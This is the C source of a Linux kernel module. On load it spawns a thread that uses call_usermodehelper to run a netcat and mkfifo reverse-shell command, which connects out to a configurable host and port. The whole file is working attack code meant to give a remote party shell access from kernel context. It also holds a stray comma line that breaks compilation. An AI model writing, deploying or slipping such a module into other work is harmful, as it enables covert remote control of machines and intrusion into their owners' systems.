#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kthread.h>
#include <linux/delay.h>

MODULE_LICENSE("GPL");

static char *target_ip = "192.168.35.181"; // ReverseShell IP
module_param(target_ip, charp, 0644);

static int port = 1234; // ReverseShell Port
module_param(port, int, 0644);

static int reverse_shell(void *data)
{
    
    char command[256];
    char *argv[] = { "/bin/sh", "-c", command, NULL };
    char *envp[] = { "HOME=/", "PATH=/sbin:/bin:/usr/sbin:/usr/bin", NULL };
    
    // netcat Reverse Shell
    snprintf(command, sizeof(command), 
             "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc %s %d > /tmp/f &", 
             target_ip, port);
    
    printk(KERN_INFO "Executing netcat reverse shell\n");
    
    int ret = call_usermodehelper(argv[0], argv, envp, UMH_WAIT_PROC);
    printk(KERN_INFO "Netcat command result: %d\n", ret);
    ,
    return ret;
}

static struct task_struct *thread;

static int __init revshell_init(void)
{
    printk(KERN_INFO "Netcat reverse shell module loaded\n");
    
    thread = kthread_run(reverse_shell, NULL, "nc_revshell");
    if (IS_ERR(thread)) {
        printk(KERN_ERR "Failed to create thread\n");
        return PTR_ERR(thread);
    }
    
    return 0;
}

static void __exit revshell_exit(void)
{
    if (thread && !IS_ERR(thread)) {
        kthread_stop(thread);
    }
    printk(KERN_INFO "Module unloaded\n");
}

module_init(revshell_init);
module_exit(revshell_exit);